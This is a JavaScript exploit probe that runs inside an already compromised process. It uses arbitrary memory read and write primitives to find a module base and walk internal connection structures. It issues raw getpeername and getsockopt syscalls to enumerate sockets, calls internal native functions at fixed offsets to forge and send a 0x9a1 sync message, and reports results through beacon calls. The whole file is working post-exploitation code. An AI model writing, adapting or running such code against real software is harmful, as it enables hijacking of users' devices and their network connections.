// probe466 — diagnose the 0x9a1 send: connection fields, socket fds/types, and
// whether 0x70b210 actually enqueued/flushed the encoder.
//
// Facts from static analysis:
//  0x70b210(conn, &enc, options=1, flags=0x100000002): on enqueue it does
//    `mov rdx,[S]; mov qword [S],0` (0x70b598) -> *(u64*)S == 0.
//  Conn outgoing ring: head +0xb8, tail +0xc0, data +0xc8, cap +0xd0.
//  Conn flags: +0x21 connected, +0x22, +0x58, +0x5c, lock +0xb0, wake +0x30.
//  0x9a1 is a sync message; the header flag byte (wire+0) is set to 1/2 by the
//  send path (0x710ee0).
// Rounds: 0 getpeername 0..15 | 1 getsockopt SO_TYPE | 2 build+send | 3 summary
const SYS = { getpeername: 31, getsockopt: 118 };
const N = 16;
const SOL_FB = 0xffff, SO_TYPE_FB = 0x1008; // FreeBSD
const SOL_LX = 1, SO_TYPE_LX = 3;           // Linux
let sas = 0, lens = 0, opv = 0, opl = 0, S = 0;
let base = 0n, conn = 0n, pageID = 0n, wp = 0n, map = 0n;
let gres = [], connfds = [], sret = [], stype = [], sfd = [];
let connHex0 = '', connHex1 = '', small = '';
let encAfter = -1n, sendRet = -1, lockB0 = -1, ringFound = -1, queueState = '';

function recon() {
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    wp = BigInt.asUintN(64, read64(Number(base + 0x336e268n)));
    conn = BigInt.asUintN(64, read64(Number(wp + 0x20n)));
    map = BigInt.asUintN(64, read64(Number(wp + 0x78n)));
    let mask = 0;
    try { mask = Number(BigInt.asUintN(32, read64(Number(map - 8n)))) & 0xffff; } catch (e) {}
    const vt = base + 0x31bc320n;
    pageID = 0n;
    for (let i = 0; i <= mask && i < 0x400; i++) {
      try {
        const key = BigInt.asUintN(64, read64(Number(map + BigInt(i * 16))));
        if (key === 0n || key === 0xffffffffffffffffn) continue;
        const val = BigInt.asUintN(64, read64(Number(map + BigInt(i * 16 + 8))));
        if (val < 0x1000n) continue;
        if (BigInt.asUintN(64, read64(Number(val))) === vt) { pageID = key; break; }
      } catch (e) {}
    }
  } catch (e) { beacon('P466ERR', String(e)); }
}
function poc_prepare() {
  recon();
  try {
    const bytes = read_memory(Number(conn), 0x100, 'CONN');
    connHex0 = hex_bytes(bytes.slice(0, 0x80));
    connHex1 = hex_bytes(bytes.slice(0x80, 0x100));
    const s = [];
    for (let off = 0; off + 4 <= 0x100; off += 4) {
      const v = (bytes[off] | (bytes[off + 1] << 8) | (bytes[off + 2] << 16) | (bytes[off + 3] << 24)) >>> 0;
      if (v > 2 && v < 0x40) s.push(off.toString(16) + '=' + v);
    }
    small = s.join(',');
  } catch (e) { beacon('P466CERR', String(e)); }
  sas = malloc(N * 0x80); lens = malloc(N * 4); opv = malloc(64 * 4); opl = malloc(64 * 4);
  for (let i = 0; i < N; i++) { write32(lens + i * 4, 0x80); write32(sas + i * 0x80, 0); }
  for (let k = 0; k < 64; k++) write32(opl + k * 4, 4);
  S = malloc(0x240);
  for (let i = 0; i < 0x240; i++) write8(S + i, 0);
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
  beacon('P466R', `base=0x${base.toString(16)}|conn=0x${conn.toString(16)}|pageID=0x${pageID.toString(16)}`);
  beacon('P466C0', connHex0);
  beacon('P466C1', connHex1);
  beacon('P466S', small || 'none');
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) {
    const c = [];
    for (let i = 0; i < N; i++) c.push({ rax: SYS.getpeername, address: t.syscall_wrapper, args: [i, sas + i * 0x80, lens + i * 4], tag: 'g' + i });
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  if (R === 1) {
    const c = [];
    let k = 0;
    for (const fd of connfds) {
      c.push({ rax: SYS.getsockopt, address: t.syscall_wrapper, args: [fd, SOL_FB, SO_TYPE_FB, opv + k * 4, opl + k * 4], tag: 'fb' + fd }); sfd.push(fd); sret.push(k); k++;
      c.push({ rax: SYS.getsockopt, address: t.syscall_wrapper, args: [fd, SOL_LX, SO_TYPE_LX, opv + k * 4, opl + k * 4], tag: 'lx' + fd }); sfd.push(fd); sret.push(k); k++;
    }
    c.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return c;
  }
  if (R === 2) {
    if (pageID === 0n || conn < 0x1000n) return [{ address: t.errno_fn, args: [], tag: 'errno' }];
    const encAddr = Number(base) + 0x70b190;
    const sendAddr = Number(base) + 0x70b210;
    return [
      { address: encAddr, args: [S, Number(conn), 0x9a1, Number(pageID), S + 8, 0], tag: 'enc' },
      { address: sendAddr, args: [Number(conn), S, 1, 0x100000002, 0, 0], tag: 'send' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) {
    connfds = [];
    for (let i = 0; i < N; i++) { gres[i] = n(v[1 + i]); if (gres[i] === 0) connfds.push(i); }
    beacon('P466G', `conn=${connfds.join(',') || 'none'}|rets=${gres.join(',')}`);
    return false;
  }
  if (R === 1) {
    const parts = [];
    for (let j = 0; j < sfd.length; j++) {
      const ret = n(v[1 + j]);
      const k = sret[j];
      let val = -1;
      try { val = read_uint32(read_memory(opv + k * 4, 4, 'opt'), 0); } catch (e) {}
      parts.push(`${sfd[j]}:${ret}/${val}`);
    }
    beacon('P466T', `so=${parts.join(',') || 'none'}`);
    return false;
  }
  if (R === 2) {
    sendRet = n(v[2]);
    try { encAfter = BigInt.asUintN(64, read64(S)); } catch (e) { encAfter = -3n; }
    try {
      lockB0 = read_uint8(read_memory(Number(conn + 0xb0n), 1, 'lk'), 0);
      const head = BigInt.asUintN(64, read64(Number(conn + 0xb8n)));
      const tail = BigInt.asUintN(64, read64(Number(conn + 0xc0n)));
      const data = BigInt.asUintN(64, read64(Number(conn + 0xc8n)));
      const cap = BigInt.asUintN(64, read64(Number(conn + 0xd0n)));
      queueState = `h=${head.toString(16)}|t=${tail.toString(16)}|d=0x${data.toString(16)}|c=${cap}`;
      ringFound = 0;
      if (data > 0x1000n && cap > 0n && cap < 0x10000n) {
        const cnt = Number(cap) < 0x400 ? Number(cap) : 0x400;
        for (let i = 0; i < cnt; i++) {
          try {
            const e = BigInt.asUintN(64, read64(Number(data + BigInt(i * 8))));
            if (e === encAfter && e > 0x1000n) ringFound = 1;
          } catch (e) {}
        }
      }
    } catch (e) { queueState = 'err=' + String(e); }
    beacon('P466D', `send=${sendRet}|Sstar=0x${encAfter.toString(16)}|lock=0x${lockB0.toString(16)}|ring=${ringFound}|${queueState}`);
    return false;
  }
  beacon('P466', `pageID=0x${pageID.toString(16)}|connfds=${connfds.join(',')}|send=${sendRet}|ring=${ringFound}`);
  return false;
}
function poc_finish() {}
